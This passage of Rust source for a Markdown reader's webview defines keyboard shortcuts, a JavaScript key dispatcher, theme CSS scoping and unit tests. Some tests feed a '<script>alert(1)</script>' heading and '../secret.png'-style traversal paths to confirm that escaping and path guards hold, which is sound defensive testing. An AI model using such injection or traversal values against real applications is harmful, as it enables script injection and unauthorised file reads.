        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["j", "arrowdown"],
        action: "scrollDown",
        label: "j / Down",
        description: "向下滚动",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["k", "arrowup"],
        action: "scrollUp",
        label: "k / Up",
        description: "向上滚动",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &[" ", "pagedown"],
        action: "pageDown",
        label: "Space / PgDn",
        description: "向下翻页",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["pageup"],
        action: "pageUp",
        label: "PgUp",
        description: "向上翻页",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["g", "home"],
        action: "goTop",
        label: "g / Home",
        description: "回到文档开头",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["G", "end"],
        action: "goBottom",
        label: "G / End",
        description: "跳到文档末尾",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["mod++", "mod+="],
        action: "zoomIn",
        label: "Ctrl/Cmd + +",
        description: "放大",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+-"],
        action: "zoomOut",
        label: "Ctrl/Cmd + -",
        description: "缩小",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+0"],
        action: "zoomReset",
        label: "Ctrl/Cmd + 0",
        description: "重置缩放",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+b"],
        action: "toggleToc",
        label: "Ctrl/Cmd + B",
        description: "显示或隐藏左侧目录",
        fires_while_typing: true,
    },
    Shortcut {
        // A bare key, not `mod+d`: Ghostty, iTerm2 and Terminal.app all bind
        // Cmd+D and Cmd+Shift+D to splitting a pane, and a reader coming from
        // one reaches for that combination expecting a split. `t` is free in
        // all three backends, which is why it was picked.
        bindings: &["t"],
        action: "toggleTheme",
        label: "t",
        description: "切换浅色 / 深色主题",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["f"],
        action: "toggleFocus",
        label: "f",
        description: "进入或退出专注模式",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["mod+p"],
        action: "print",
        label: "Ctrl/Cmd + P",
        description: "打印或导出为 PDF",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["?"],
        action: "toggleHelp",
        label: "?",
        description: "显示或隐藏快捷键列表",
        fires_while_typing: false,
    },
];

/// Minimal HTML escaping for text interpolated into the generated page.
fn escape_html(text: &str) -> String {
    text.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// The shortcut table shown by the `?` overlay, built from [`SHORTCUTS`] so the
/// documentation can never drift from the actual bindings.
fn build_shortcuts_help_html() -> String {
    let mut rows = String::new();
    for sc in SHORTCUTS {
        rows.push_str(&format!(
            "<tr><td><kbd>{}</kbd></td><td>{}</td></tr>",
            escape_html(sc.label),
            escape_html(sc.description)
        ));
    }
    format!(
        r#"<div id="shortcuts-overlay"><div id="shortcuts-panel"><p class="shortcuts-kicker">KEYBOARD / 阅读快捷键</p><h2>键盘快捷键</h2><table>{rows}</table></div></div>"#
    )
}

/// The binding table handed to the page, so the JS dispatcher and the help
/// overlay share a single source of truth.
fn bindings_json() -> String {
    let entries: Vec<serde_json::Value> = SHORTCUTS
        .iter()
        .map(|sc| {
            serde_json::json!({
                "action": sc.action,
                "bindings": sc.bindings,
                "firesWhileTyping": sc.fires_while_typing,
            })
        })
        .collect();
    serde_json::to_string(&entries).unwrap_or_else(|_| "[]".to_string())
}

const KEYBOARD_JS: &str = r"
(function() {
    var BINDINGS = __MDR_BINDINGS__;
    var byToken = {};
    BINDINGS.forEach(function(entry) {
        entry.bindings.forEach(function(token) { byToken[token] = entry; });
    });

    var ZOOM_STEPS = [70, 80, 90, 100, 110, 125, 150, 175, 200];
    var DEFAULT_ZOOM = 3;
    var zoomIdx = DEFAULT_ZOOM;
    function applyZoom() {
        document.body.style.zoom = String(ZOOM_STEPS[zoomIdx] / 100);
    }

    function el(id) { return document.getElementById(id); }
    function isVisible(node) { return node && (node.classList.contains('is-open') || (node.style.display !== 'none' && node.style.display !== '')); }
    // `.content` lays out with `overflow: visible`, so the page scrolls as a
    // whole: `document.scrollingElement` is the node that moves, and `window`
    // is the API that moves it.
    function scroller() {
        return document.scrollingElement || document.documentElement;
    }
    function systemTheme() {
        return (window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) ? 'dark' : 'light';
    }

    function closeOverlays() {
        var help = el('shortcuts-overlay');
        if (isVisible(help)) {
            help.classList.remove('is-open');
            help.style.display = 'none';
            return;
        }
        var expanded = el('expand-overlay');
        if (isVisible(expanded) && window.mdrUI) { window.mdrUI.closePreview(); return; }
        if (window.closeSearch) window.closeSearch();
        var filter = el('outlineFilter');
        if (filter) { filter.value = ''; filter.dispatchEvent(new Event('input')); filter.blur(); }
    }

    window.mdrActions = {
        quit: function() {
            if (window.ipc && window.ipc.postMessage) window.ipc.postMessage('__MDR_IPC_QUIT__');
        },
        openSearch: function() {
            var bar = el('searchBar');
            if (!bar) return;
            bar.style.display = 'flex';
            var input = el('searchInput');
            if (input) { input.focus(); input.select(); }
        },
        searchNext: function() { if (window.searchNav) window.searchNav(1); },
        searchPrev: function() { if (window.searchNav) window.searchNav(-1); },
        closeOverlays: closeOverlays,
        scrollDown: function() {
            if (window.mdrUI && window.mdrUI.isSplit() && window.mdrUI.scrollFocused(80)) return;
            if (window.mdrUI && window.mdrUI.isColumnMode()) { window.mdrUI.pageColumns(1); return; }
            window.scrollBy(0, 80);
        },
        scrollUp: function() {
            if (window.mdrUI && window.mdrUI.isSplit() && window.mdrUI.scrollFocused(-80)) return;
            if (window.mdrUI && window.mdrUI.isColumnMode()) { window.mdrUI.pageColumns(-1); return; }
            window.scrollBy(0, -80);
        },
        pageDown: function() {
            if (window.mdrUI && window.mdrUI.isSplit() && window.mdrUI.scrollFocused(window.innerHeight * 0.9)) return;
            if (window.mdrUI && window.mdrUI.isColumnMode()) { window.mdrUI.pageColumns(1); return; }
            window.scrollBy(0, window.innerHeight * 0.9);
        },
        pageUp: function() {
            if (window.mdrUI && window.mdrUI.isSplit() && window.mdrUI.scrollFocused(-window.innerHeight * 0.9)) return;
            if (window.mdrUI && window.mdrUI.isColumnMode()) { window.mdrUI.pageColumns(-1); return; }
            window.scrollBy(0, -window.innerHeight * 0.9);
        },
        goTop: function() {
            if (window.mdrUI) { window.mdrUI.scrollToTopEdge(); return; }
            window.scrollTo(0, 0);
        },
        goBottom: function() {
            if (window.mdrUI) { window.mdrUI.scrollToBottomEdge(); return; }
            window.scrollTo(0, scroller().scrollHeight);
        },
        zoomIn: function() { if (zoomIdx < ZOOM_STEPS.length - 1) { zoomIdx++; applyZoom(); } },
        zoomOut: function() { if (zoomIdx > 0) { zoomIdx--; applyZoom(); } },
        zoomReset: function() { zoomIdx = DEFAULT_ZOOM; applyZoom(); },
        toggleToc: function() {
            if (window.mdrUI) { window.mdrUI.toggleSidebar(); return; }
            document.body.classList.toggle('toc-hidden');
        },
        toggleTheme: function() {
            if (window.mdrUI) { window.mdrUI.toggleTheme(); return; }
            var root = document.documentElement;
            var current = root.getAttribute('data-theme') || systemTheme();
            root.setAttribute('data-theme', current === 'dark' ? 'light' : 'dark');
        },
        focusOutline: function() { if (window.mdrUI) window.mdrUI.focusOutline(); },
        toggleFocus: function() { if (window.mdrUI) window.mdrUI.toggleFocus(); },
        print: function() { window.print(); },
        toggleHelp: function() {
            var help = el('shortcuts-overlay');
            if (!help) return;
            var open = help.classList.toggle('is-open');
            help.style.display = open ? 'flex' : 'none';
        }
    };

    function tokenFor(e) {
        if (!e.key) return '';
        var key = (e.key.length === 1) ? e.key : e.key.toLowerCase();
        return ((e.ctrlKey || e.metaKey) ? 'mod+' : '') + key;
    }

    function isTyping() {
        var node = document.activeElement;
        if (!node) return false;
        return node.tagName === 'INPUT' || node.tagName === 'TEXTAREA' || node.isContentEditable;
    }

    document.addEventListener('keydown', function(e) {
        var entry = byToken[tokenFor(e)];
        if (!entry) return;
        if (!entry.firesWhileTyping && isTyping()) return;
        var action = window.mdrActions[entry.action];
        if (!action) return;
        e.preventDefault();
        action(e);
    });

    var help = el('shortcuts-overlay');
    if (help) {
        help.addEventListener('click', function(e) {
            if (e.target === help) { help.classList.remove('is-open'); help.style.display = 'none'; }
        });
    }
})();
";

/// The keyboard layer of the generated page: the binding table plus its dispatcher.
fn keyboard_script() -> String {
    KEYBOARD_JS
        .replace("__MDR_BINDINGS__", &bindings_json())
        .replace("__MDR_IPC_QUIT__", IPC_QUIT)
}

// --- Theme toggle ---------------------------------------------------------

/// Re-emit the `prefers-color-scheme` rules of `css` under an explicit
/// `html[data-theme="..."]` scope, so the theme can also be switched by hand.
/// Rules behind any other media query are left out.
fn theme_override_css(css: &str) -> String {
    let mut out = String::new();
    let mut cursor = 0;
    while let Some(offset) = css[cursor..].find("@media") {
        let at = cursor + offset;
        let Some(open_offset) = css[at..].find('{') else {
            break;
        };
        let open = at + open_offset;
        let prelude = &css[at..open];

        let mut depth = 0usize;
        let mut close = None;
        for (idx, ch) in css[open..].char_indices() {
            match ch {
                '{' => depth += 1,
                '}' => {
                    depth -= 1;
                    if depth == 0 {
                        close = Some(open + idx);
                        break;
                    }
                }
                _ => {}
            }
        }
        let Some(close) = close else {
            break;
        };

        if prelude.contains("prefers-color-scheme") {
            let theme = if prelude.contains("dark") {
                Some("dark")
            } else if prelude.contains("light") {
                Some("light")
            } else {
                None
            };
            if let Some(theme) = theme {
                out.push_str(&scope_rules_to_theme(&css[open + 1..close], theme));
            }
        }
        cursor = close + 1;
    }
    out
}

/// Prefix every selector of `rules` with the themed root selector.
/// `:root` is replaced rather than nested, since it *is* the themed element.
fn scope_rules_to_theme(rules: &str, theme: &str) -> String {
    let scope = format!(r#"html[data-theme="{theme}"]"#);
    let mut out = String::new();
    let mut rest = rules;
    while let Some(open) = rest.find('{') {
        let Some(close_offset) = rest[open..].find('}') else {
            break;
        };
        let close = open + close_offset;
        let selectors = rest[..open].trim();
        if !selectors.is_empty() {
            let scoped: Vec<String> = selectors
                .split(',')
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(|s| match s.strip_prefix(":root") {
                    Some(tail) => format!("{scope}{tail}"),
                    None => format!("{scope} {s}"),
                })
                .collect();
            out.push_str(&scoped.join(","));
            out.push_str(" {");
            out.push_str(&rest[open + 1..close]);
            out.push_str("}\n");
        }
        rest = &rest[close + 1..];
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn toc_lists_only_the_headings_that_organise_the_document() {
        let entry = |level, text: &str| toc::TocEntry {
            level,
            text: text.to_string(),
            anchor: text.to_lowercase(),
        };
        let html = build_toc_html(&[
            entry(1, "A"),
            entry(2, "B"),
            entry(3, "D"),
            entry(4, "Deep detail"),
            entry(1, "E"),
        ]);
        assert!(
            html.contains(r##"<li class="toc-h1"><a href="#a">A</a></li>"##),
            "{html}"
        );
        assert!(
            html.contains(r##"<li class="toc-h3"><a href="#d">D</a></li>"##),
            "{html}"
        );
        assert!(
            !html.contains("Deep detail"),
            "H4+ belongs in the page, not the TOC: {html}"
        );
    }

    #[test]
    fn toc_heading_text_is_escaped() {
        // The page allows inline scripts, so a heading that contains markup
        // must not reach the sidebar as markup.
        let html = build_toc_html(&[toc::TocEntry {
            level: 1,
            text: "x <script>alert(1)</script>".to_string(),
            anchor: "x".to_string(),
        }]);
        assert!(!html.contains("<script>"), "{html}");
        assert!(
            html.contains("<a href=\"#x\">x &lt;script&gt;alert(1)&lt;/script&gt;</a>"),
            "{html}"
        );
    }

    #[test]
    fn build_html_does_not_block_clipboard_in_csp() {
        let toc = vec![];
        let html = build_html("<p>Hello</p>", &toc);
        // CSP must NOT block clipboard API — it should either omit clipboard restrictions
        // or not have a restrictive default-src that prevents copy operations
        // The key is that the webview's native copy (Cmd+C/Ctrl+C) works through
        // the OS menu, not through CSP-gated JavaScript APIs
        assert!(
            html.contains("Content-Security-Policy"),
            "CSP should be present"
        );
        // Verify CSP doesn't block scripts (needed for search, mermaid, etc.)
        assert!(
            html.contains("script-src 'unsafe-inline'"),
            "Scripts must be allowed for search to work"
        );
    }

    // --- highlight.js / KDL highlighting tests ---

    #[test]
    fn highlight_js_injected_when_code_blocks_present() {
        let toc = vec![];
        let body = r#"<pre><code class="language-rust">fn main() {}</code></pre>"#;
        let html = build_html(body, &toc);
        assert!(
            html.contains("hljs.highlightAll()"),
            "hljs.highlightAll() must be present when code blocks exist"
        );
        assert!(
            html.contains("hljsDefineKdl"),
            "KDL language definition must be injected"
        );
        assert!(
            html.contains("hljs.registerLanguage('kdl'"),
            "KDL must be registered with highlight.js"
        );
    }

    #[test]
    fn highlight_js_not_injected_for_prose_only() {
        let toc = vec![];
        let html = build_html("<p>No code here</p>", &toc);
        assert!(
            !html.contains("hljs.highlightAll()"),
            "hljs should not be injected for prose-only content"
        );
        assert!(
            !html.contains("hljsDefineKdl"),
            "KDL grammar should not be injected for prose-only content"
        );
    }

    #[test]
    fn kdl_grammar_registers_correct_language_name() {
        // The grammar file must declare hljsDefineKdl and reference 'kdl' as the language name
        assert!(
            HIGHLIGHT_KDL.contains("hljsDefineKdl"),
            "Grammar must export hljsDefineKdl function"
        );
        assert!(
            HIGHLIGHT_KDL.contains("name: 'KDL'"),
            "Grammar must declare name: 'KDL'"
        );
        assert!(
            HIGHLIGHT_KDL.contains("aliases: ['kdl']"),
            "Grammar must include 'kdl' alias"
        );
    }

    #[test]
    fn kdl_grammar_covers_key_token_types() {
        // Verify the grammar handles all major KDL v2 token types
        assert!(
            HIGHLIGHT_KDL.contains("title.function"),
            "Node names need title.function scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'attr'"),
            "Property keys need attr scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'string'"),
            "Strings need string scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'number'"),
            "Numbers need number scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'literal'"),
            "Keyword literals need literal scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'type'"),
            "Type annotations need type scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'comment'"),
            "Comments need comment scope"
        );
    }

    #[test]
    fn kdl_grammar_handles_all_literals() {
        // #true #false #null #inf #-inf #nan must all be covered
        assert!(
            HIGHLIGHT_KDL.contains("#(?:true|false|null|nan|-inf|inf)")
                || (HIGHLIGHT_KDL.contains("true")
                    && HIGHLIGHT_KDL.contains("false")
                    && HIGHLIGHT_KDL.contains("null")
                    && HIGHLIGHT_KDL.contains("inf")),
            "Grammar must cover all KDL v2 keyword literals"
        );
    }

    #[test]
    fn kdl_grammar_handles_raw_strings() {
        // Raw strings #"..."# syntax must be present
        assert!(
            HIGHLIGHT_KDL.contains("#+\""),
            "Grammar must handle raw string start #\""
        );
        assert!(
            HIGHLIGHT_KDL.contains("\"#+"),
            "Grammar must handle raw string end \"#"
        );
    }

    #[test]
    fn kdl_grammar_handles_slashdash() {
        assert!(
            HIGHLIGHT_KDL.contains("/-"),
            "Grammar must handle slashdash comments"
        );
    }

    #[test]
    fn highlight_css_includes_both_themes() {
        assert!(
            HIGHLIGHT_CSS.contains("prefers-color-scheme:light"),
            "Must include light theme"
        );
        assert!(
            HIGHLIGHT_CSS.contains("prefers-color-scheme:dark"),
            "Must include dark theme"
        );
        // Both themes must define .hljs background
        assert!(
            HIGHLIGHT_CSS.contains("#fff"),
            "Light theme must set white background"
        );
        assert!(
            HIGHLIGHT_CSS.contains("#0d1117"),
            "Dark theme must set dark background"
        );
    }

    #[test]
    fn highlight_css_includes_kdl_overrides() {
        // Node names: bold red
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-title"),
            "KDL node name override must be present"
        );
        assert!(
            HIGHLIGHT_CSS.contains("font-weight:bold"),
            "KDL node names must be bold"
        );
        // Property keys: italic
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-attr"),
            "KDL property key override must be present"
        );
        assert!(
            HIGHLIGHT_CSS.contains("font-style:italic"),
            "KDL property keys must be italic"
        );
        // Attribute values: light blue
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-string"),
            "KDL value override must be present"
        );
        // Dark mode overrides present
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-title,.language-kdl .function_"),
            "Dark mode KDL node name override must be present"
        );
    }

    #[test]
    fn resolve_local_images_svg_rasterized_to_png() {
        let dir = std::env::temp_dir().join("mdr_test_webview_svg_raster");
        std::fs::create_dir_all(&dir).unwrap();

        let svg_content = r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect width="100" height="100" fill="red"/></svg>"#;
        std::fs::write(dir.join("test.svg"), svg_content).unwrap();

        let html = r#"<img src="test.svg" alt="test">"#;
        let result = resolve_local_images(html, &dir);

        // SVG should be rasterized to PNG data URI (not inlined as raw SVG)
        assert!(
            result.contains("data:image/png;base64,"),
            "SVG should be rasterized to PNG, got: {result}"
        );
        assert!(
            !result.contains("<svg"),
            "Raw SVG should NOT be inlined (security), got: {result}"
        );
        assert!(
            result.contains("<img"),
            "Should remain an <img> tag with PNG data URI"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_svg_with_links_is_safe() {
        // SVGs with <a> tags must NOT be inlined (they cause navigation)
        let dir = std::env::temp_dir().join("mdr_test_webview_svg_links");
        std::fs::create_dir_all(&dir).unwrap();

        let svg_with_links = r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
<a href="https://example.com"><rect width="100" height="100" fill="blue"/></a></svg>"#;
        std::fs::write(dir.join("logo.svg"), svg_with_links).unwrap();

        let html = r#"<img src="logo.svg" alt="logo">"#;
        let result = resolve_local_images(html, &dir);

        // Must NOT contain raw SVG with links
        assert!(
            !result.contains("href=\"https://example.com\""),
            "SVG links must not leak into page, got: {result}"
        );
        assert!(
            result.contains("data:image/png;base64,"),
            "Should be rasterized to safe PNG, got: {result}"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_non_svg_uses_data_uri() {
        let dir = std::env::temp_dir().join("mdr_test_webview_png_datauri");
        std::fs::create_dir_all(&dir).unwrap();

        let png_path = dir.join("test.png");
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(&png_path).unwrap();

        let html = r#"<img src="test.png" alt="pixel">"#;
        let result = resolve_local_images(html, &dir);

        assert!(
            result.contains("data:image/png;base64,"),
            "PNG should use data URI, got: {result}"
        );
        assert!(
            result.contains("<img"),
            "img tag should be preserved for PNG, got: {result}"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_preserves_remote_urls_when_they_cannot_be_fetched() {
        // Remote images are now inlined when they can be downloaded (#60), so
        // the guarantee this test protects is the fallback: when the download
        // does not happen, the tag must come out untouched rather than broken.
        // Offline mode plus a `.invalid` host (RFC 2606: never resolvable) make
        // sure no request leaves the machine, whatever the global offline flag
        // does in parallel tests.
        let dir = std::env::temp_dir();
        let html = r#"<img src="https://example.invalid/image.svg" alt="remote">"#;

        crate::core::set_offline(true);
        let result = resolve_local_images(html, &dir);
        crate::core::set_offline(false);

        assert_eq!(
            result, html,
            "An unreachable remote URL must be preserved unchanged"
        );
    }

    #[test]
    fn a_remote_url_is_unescaped_before_being_fetched() {
        assert_eq!(
            unescape_url_entities("https://img.shields.io/b.svg?a=1&amp;b=2"),
            "https://img.shields.io/b.svg?a=1&b=2"
        );
        assert_eq!(
            unescape_url_entities("https://example.com/a.png"),
            "https://example.com/a.png"
        );
    }

    #[test]
    fn remote_images_are_recognised_as_fetchable() {
        // The substitution path itself needs the network, so what is tested
        // here is the branch selection: an http(s) src goes to the fetcher
        // (which declines while offline) and never to the local-file resolver.
        assert!(crate::core::net::is_remote_url(
            "https://example.invalid/a.png"
        ));
        crate::core::set_offline(true);
        let inlined = crate::core::net::remote_image_data_uri("https://example.invalid/a.png");
        crate::core::set_offline(false);
        assert_eq!(inlined, None, "offline mode must not download anything");
    }

    #[test]
    fn resolve_local_images_subdirectory_paths() {
        // Simulate the real-world scenario: images in subdirectories
        let dir = std::env::temp_dir().join("mdr_test_webview_subdir");
        let img_dir = dir.join("assets").join("screenshots");
        std::fs::create_dir_all(&img_dir).unwrap();

        // Create a real PNG file in subdirectory
        let png_path = img_dir.join("chart.png");
        let mut img = image::RgbaImage::new(2, 2);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(&png_path).unwrap();

        // This is what comrak generates from ![alt](assets/screenshots/chart.png)
        let html = r#"<img src="assets/screenshots/chart.png" alt="Revenue chart" />"#;
        let result = resolve_local_images(html, &dir);

        assert!(
            result.contains("data:image/png;base64,"),
            "PNG in subdirectory should be resolved to data URI, got: {}",
            &result[..result.len().min(200)]
        );
        assert!(result.contains("<img"), "Should still be an img tag");
        assert!(
            result.contains("alt=\"Revenue chart\""),
            "Alt text should be preserved"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_empty_base_dir() {
        // When file_path.parent() is empty (bare filename), base_dir is ""
        // This should still work for files that exist relative to CWD
        let dir = std::env::temp_dir().join("mdr_test_webview_empty_base");
        std::fs::create_dir_all(&dir).unwrap();

        let png_path = dir.join("test.png");
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([0, 255, 0, 255]));
        img.save(&png_path).unwrap();

        // With proper base_dir, it should work
        let html = r#"<img src="test.png" alt="test" />"#;
        let result = resolve_local_images(html, &dir);
        assert!(
            result.contains("data:image/png;base64,"),
            "Should resolve with proper base_dir, got: {}",
            &result[..result.len().min(200)]
        );

        // With empty base_dir, the file won't be found (unless CWD happens to match)
        let empty = std::path::PathBuf::from("");
        let result2 = resolve_local_images(html, &empty);
        // This will likely NOT find the file since CWD != dir
        // The tag should be returned unchanged
        assert!(
            result2.contains("src=\"test.png\"") || result2.contains("data:image/png;base64,"),
            "With empty base_dir, should either find file or return original, got: {}",
            &result2[..result2.len().min(200)]
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_comrak_output_format() {
        // Test with the exact HTML format comrak produces from markdown images
        let dir = std::env::temp_dir().join("mdr_test_webview_comrak_format");
        let screenshots_dir = dir.join("assets").join("screenshots");
        std::fs::create_dir_all(&screenshots_dir).unwrap();

        let png_path = screenshots_dir.join("revenue.png");
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([0, 0, 255, 255]));
        img.save(&png_path).unwrap();

        // Comrak generates self-closing tags with alt attribute
        let html = r#"<p><img src="assets/screenshots/revenue.png" alt="Monthly Revenue Growth — Jan 2023 to Feb 2026" /></p>"#;
        let result = resolve_local_images(html, &dir);

        assert!(
            result.contains("data:image/png;base64,"),
            "Comrak-style img tag should be resolved, got: {}",
            &result[..result.len().min(300)]
        );
        assert!(
            result.contains("alt=\"Monthly Revenue Growth"),
            "Alt text with special chars should be preserved"
        );
        assert!(
            result.contains("<p>") && result.contains("</p>"),
            "Surrounding <p> tags should be preserved"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_multiple_images_in_html() {
        // Test multiple images in a single HTML string
        let dir = std::env::temp_dir().join("mdr_test_webview_multi_img");
        std::fs::create_dir_all(&dir).unwrap();

        for name in &["a.png", "b.png"] {
            let path = dir.join(name);
            let mut img = image::RgbaImage::new(1, 1);
            img.put_pixel(0, 0, image::Rgba([128, 128, 128, 255]));
            img.save(&path).unwrap();
        }

        let html = r#"<p><img src="a.png" alt="A" /></p><p><img src="b.png" alt="B" /></p>"#;
        let result = resolve_local_images(html, &dir);

        // Both images should be resolved
        let count = result.matches("data:image/png;base64,").count();
        assert_eq!(
            count,
            2,
            "Both images should be resolved to data URIs, got {} matches in: {}",
            count,
            &result[..result.len().min(300)]
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn rasterize_svg_to_png_data_uri_basic() {
        let dir = std::env::temp_dir().join("mdr_test_rasterize_svg");
        std::fs::create_dir_all(&dir).unwrap();

        let svg = r#"<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" width="50" height="50"><circle cx="25" cy="25" r="20" fill="blue"/></svg>"#;
        let path = dir.join("test.svg");
        std::fs::write(&path, svg).unwrap();

        let result = rasterize_svg_to_png_data_uri(&path).unwrap();
        assert!(result.starts_with("data:image/png;base64,"));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_allows_a_parent_directory_inside_the_project() {
        // `docs/page.md` referencing `../images/logo.png` is the layout #61 is
        // about: legitimate, and previously blocked.
        let dir = std::env::temp_dir().join("mdr_test_webview_project_images");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".git")).unwrap();
        std::fs::create_dir_all(dir.join("docs")).unwrap();
        std::fs::create_dir_all(dir.join("images")).unwrap();

        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([1, 2, 3, 255]));
        img.save(dir.join("images/logo.png")).unwrap();

        let html = r#"<img src="../images/logo.png" alt="logo">"#;
        let result = resolve_local_images(html, &dir.join("docs"));

        assert!(
            result.contains("data:image/png;base64,"),
            "An image of the enclosing project must be inlined, got: {}",
            &result[..result.len().min(200)]
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_blocks_traversal_out_of_the_project() {
        // Same widening as above, but the target sits outside the project: the
        // guard must still refuse it.
        let dir = std::env::temp_dir().join("mdr_test_webview_project_escape");
        let _ = std::fs::remove_dir_all(&dir);
        let proj = dir.join("proj");
        std::fs::create_dir_all(proj.join(".git")).unwrap();
        std::fs::create_dir_all(proj.join("docs")).unwrap();

        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(dir.join("secret.png")).unwrap();

        let html = r#"<img src="../../secret.png" alt="secret">"#;
        let result = resolve_local_images(html, &proj.join("docs"));

        assert!(
            !result.contains("data:image/png;base64,"),
            "Escaping the project must stay blocked, got: {}",
            &result[..result.len().min(200)]
        );
        assert!(result.contains(r#"src="../../secret.png""#), "{}", result);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_blocks_path_traversal() {
        let dir = std::env::temp_dir().join("mdr_test_webview_traversal");
        let subdir = dir.join("docs");
        std::fs::create_dir_all(&subdir).unwrap();

        // Create a file OUTSIDE the subdir (in parent)
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(dir.join("secret.png")).unwrap();

        // Try to access it via path traversal from subdir
        let html = r#"<img src="../secret.png" alt="secret">"#;
        let result = resolve_local_images(html, &subdir);

        // Should NOT resolve to data URI — the path escapes subdir
        assert!(
            !result.contains("data:image/png;base64,"),
            "Path traversal should be blocked, got: {}",
            &result[..result.len().min(200)]
        );
        assert!(
            result.contains("src=\"../secret.png\""),
            "Original src should be preserved when blocked"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    // --- keyboard shortcuts (webview backend) ---

    #[test]
    fn no_two_shortcuts_claim_the_same_binding() {
        let mut seen: Vec<&str> = Vec::new();
        for sc in SHORTCUTS {
            for binding in sc.bindings {
                assert!(
                    !seen.contains(binding),
                    "binding {:?} is claimed twice (second time by action {:?})",
                    binding,
                    sc.action
                );
                seen.push(binding);
            }
        }
    }

    #[test]
    fn every_shortcut_binding_is_a_canonical_token() {
        for sc in SHORTCUTS {
            for binding in sc.bindings {
                let key = binding.strip_prefix("mod+").unwrap_or(binding);
                assert!(!key.is_empty(), "empty key in action {:?}", sc.action);
                // Multi-character keys are DOM key names and must be lowercased,
                // so the JS dispatcher can match them after toLowerCase().
                assert!(
                    key.chars().count() == 1 || key == key.to_lowercase(),
                    "multi-char binding {:?} must be lowercase (action {:?})",
                    binding,
                    sc.action
                );
            }
        }
    }

    #[test]
    fn keyboard_script_exposes_a_handler_for_every_shortcut_action() {
        let script = keyboard_script();
        for sc in SHORTCUTS {
            assert!(
                script.contains(&format!("{}:", sc.action)),
                "{:?} is bound to {:?} but has no handler in window.mdrActions",
                sc.action,
                sc.bindings
            );
        }
    }

    #[test]
    fn keyboard_script_embeds_the_shortcut_table() {
        let script = keyboard_script();
        for sc in SHORTCUTS {
            assert!(
                script.contains(&format!(r#""action":"{}""#, sc.action)),
                "action {:?} missing from the embedded binding table",
                sc.action
            );
            for binding in sc.bindings {
                assert!(
                    script.contains(&format!(r#""{binding}""#)),
                    "binding {binding:?} missing from the embedded binding table"
                );
            }
        }
    }

    #[test]
    fn the_theme_toggle_stays_on_a_bare_key() {
        // It was `Ctrl/Cmd+D`, which the common terminals bind to splitting a
        // pane. Keeping the three backends on one bare key is the decision this
        // pins, so putting a modifier back should fail here.
        let toggle = SHORTCUTS
            .iter()
            .find(|sc| sc.action == "toggleTheme")
            .expect("the theme toggle should be in the shortcut table");
        assert_eq!(toggle.bindings, &["t"]);
    }

    #[test]
    fn bare_letter_shortcuts_do_not_fire_while_typing_in_the_search_field() {
        // Bare keys like j/k/g/n would otherwise be swallowed as navigation
        // the moment the user types them into the search input.
        for sc in SHORTCUTS {
            let bare_letter = sc
                .bindings
                .iter()
                .any(|b| !b.starts_with("mod+") && b.chars().count() == 1);
            if bare_letter {
                assert!(
                    !sc.fires_while_typing,
                    "action {:?} binds a bare key and must not fire while typing",
                    sc.action
                );
            }
        }
        let script = keyboard_script();
        assert!(
            script.contains("firesWhileTyping"),
            "dispatcher must honour the firesWhileTyping flag"
        );
    }

    #[test]
    fn quit_shortcut_asks_the_native_window_to_close() {
        let script = keyboard_script();
